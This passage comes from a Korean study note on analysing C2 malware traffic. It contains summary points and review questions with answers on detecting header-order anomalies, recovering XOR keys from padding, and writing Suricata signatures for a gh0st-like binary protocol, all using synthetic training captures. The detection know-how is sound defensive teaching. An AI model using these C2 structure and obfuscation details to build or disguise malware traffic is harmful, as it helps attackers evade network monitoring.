- HTTP 기반 C2는 **User-Agent, 헤더 순서, 쿠키, URL, 문서 밖 위치**&#8203;에 흔적이 남아요. 헤더 순서는 User-Agent보다 정직해요.
- 바이너리에서는 **반복되는 바이트**(채움 + XOR), **고정 문자열**, **길이 필드**, **압축 표시(`78 da` 등)**&#8203;를 찾아요.
- 짧은 데이터는 전수 대입만으로 답이 안 정해져요. 긴 메시지에서 규칙을 찾아 짧은 메시지에 적용해요.
- 분석 결과는 디섹터와 서명으로 남겨 **다시 쓰고, 다른 PC로 넓혀요.**

## 복습 문제 { #review }

**문제 1. (자료원)** 악성코드 분석 결과가 일주일 뒤에 나온대요. 그동안 통신만으로 할 수 있는 일과, 통신만으로는 알 수 없는 것을 하나씩 들어 보세요.

??? success "정답과 해설"
    할 수 있는 일: 지표를 뽑아 다른 PC에서 같은 통신을 찾기(이번 실습의 서명 5개), 디코더로 공격자의 명령과 유출 파일을 확인하기. 알 수 없는 것의 예: 받은 명령을 **실제로 실행했는지**(6절은 정황만 있음), 통신에 나오지 않은 기능(아직 쓰지 않은 명령 코드), 지속성 장치(레지스트리 등). 그래서 보고서에는 관찰과 가설을 나눠 적어요.

**문제 2. (짧은 메시지)** `<!--rv:...(133)-->`의 7바이트 데이터는 전수 대입 결과 그럴듯한 후보가 네 개였어요. 어떻게 하나를 고를 수 있었나요?

??? success "정답과 해설"
    긴 첫 메시지(65바이트)에서는 후보가 하나(71)였고, 그 값이 괄호 안 정수와 같았어요. 이 규칙(키 = 괄호 안 정수)을 짧은 메시지에 적용하면 `nop|600`이 나와요. 세 메시지 모두 같은 규칙으로 설명되니 가설의 확신이 올라가요. 짧은 데이터만 있었다면 후보를 좁히기 어려웠을 거예요.

**문제 3. (헤더 순서)** "User-Agent가 Chrome이니 브라우저 트래픽이겠죠?"라는 의견에 어떻게 답할까요?

??? success "정답과 해설"
    User-Agent는 문자열 하나라 쉽게 꾸며요. 실제 Chromium은 `Host`를 앞에, `Cookie`를 뒤에 두고 `sec-ch-ua`, `Sec-Fetch-*` 같은 헤더도 보내요(7.1절). 비컨은 `Cookie`가 첫 헤더이고 Chrome 고유의 헤더가 없어요. 또 1분 간격으로 `Accept: */*` 요청을 반복하는 건 사람이 보는 브라우저의 모습이 아니에요.

**문제 4. (채움과 키)** XOR된 본문 끝이 같은 바이트의 반복이면 왜 그 바이트가 키일 가능성이 높나요? 이 방법이 안 통하는 경우는요?

??? success "정답과 해설"
    블록 경계를 맞추려고 `0x00`으로 채운 부분은 `0x00 XOR 키 = 키`라서 키가 그대로 드러나요. 길이가 16의 배수인 것도 채움의 단서예요. 키가 여러 바이트면 반복되는 **패턴**&#8203;으로 보이고, 채움이 0이 아니거나(무작위 채움), 압축·스트림 암호(RC4, AES-CTR 등)를 쓰면 이런 반복이 나타나지 않아요.

**문제 5. (포트와 프로토콜)** 출구 방화벽 보고서에 "192.0.2.150:443 — SSL"이라고 나와요. 이 표기를 그대로 믿어도 될까요?

??? success "정답과 해설"
    **아니요.** 많은 도구가 포트 번호로 프로토콜 이름을 붙여요. 이 사례의 연결은 Client Hello가 없는 자체 바이너리 프로토콜이고, Wireshark도 큰 세그먼트에 포트만 보고 `SSL Continuation Data`를 붙였어요. 핸드셰이크가 있는지 확인하고, 가능하면 443번의 TLS가 아닌 통신은 차단하거나 경보를 걸어요.

**문제 6. (오래가는 서명)** D 프로토콜의 서명을 공격자가 매직 문자열을 바꿔도 잡히게 하려면 무엇을 검사할까요?

??? success "정답과 해설"
    구조를 검사해요. 예를 들어 "TCP 데이터의 오프셋 5~8(리틀 엔디언) 값이 그 메시지 전체 길이와 같고, 오프셋 13부터 zlib 헤더(`78 01`/`78 9c`/`78 da`)가 온다"는 조건이에요. Suricata에서는 `byte_test`·`byte_extract`와 `isdataat`, 또는 Lua 스크립트로 표현할 수 있어요. 오탐 시험은 필수예요.

## 참고 자료 { #references }

- 작업 환경에서 쓴 도구: tshark 4.2.2(Lua 5.2), tcpflow, xxd, 파이썬 3.13, Suricata 7.0.3, Chromium 158(Playwright), curl 8.5.0. 실행 결과는 2026-12-14(KST)에 얻었습니다.
- Google Cloud(Mandiant), [Mandiant Exposes APT1](https://cloud.google.com/blog/topics/threat-intelligence/mandiant-exposes-apt1-chinas-cyber-espionage-units/)(2013 보고서 소개), Malpedia [WEBC2-YAHOO](https://malpedia.caad.fkie.fraunhofer.de/details/win.webc2_yahoo). 확인: 2026-12-14.
- Zeek, [Zeek 5.0](https://zeek.org/2022/07/zeek-5-0/)(Spicy 기본 포함). 확인: 2026-12-14.
- Infosec Institute, [Gh0st RAT Part 2: Packet Structure and Defense Measures](https://www.infosecinstitute.com/resources/malware-analysis/gh0st-rat-part-2-packet-structure-defense-measures)(5바이트 표시, 전체 길이, 압축 전 길이, zlib). 확인: 2026-12-14.
- MITRE ATT&CK, [gh0st RAT (S0032)](https://attack.mitre.org/software/S0032/). 확인: 2026-12-14.
- Wireshark, [Wireshark 4.6.0 Release Notes](https://www.wireshark.org/docs/relnotes/wireshark-4.6.0.html)(Lua `Conversation` 객체, Libgcrypt 대칭 암호 함수). 확인: 2026-12-14.
- Suricata, [HTTP Keywords](https://docs.suricata.io/en/suricata-8.0.5/rules/http-keywords.html)(`http.header_names`, `http.user_agent`). 확인: 2026-12-14.
- 이 시리즈의 [1.10강](../part-1/lab-tcpdump-wireshark-tshark.md)(분석 도구를 일반 사용자로 실행), [4.8강](../part-4/cli-tools.md)(tcpflow), [5.1강](encoding-and-encryption.md)(Base64와 XOR), [5.5강](lab-tls-profiling.md)(비컨 간격).

!!! note "이 페이지에 대하여"
    여러 학습 자료를 바탕으로 직접 다시 쓴 개인 학습 노트입니다. 사례 pcap은 이 페이지의 스크립트로 만든 훈련용 데이터이고, 분석 결과는 모두 직접 실행해 얻었습니다. 사례와 이름, 주소는 가상입니다.
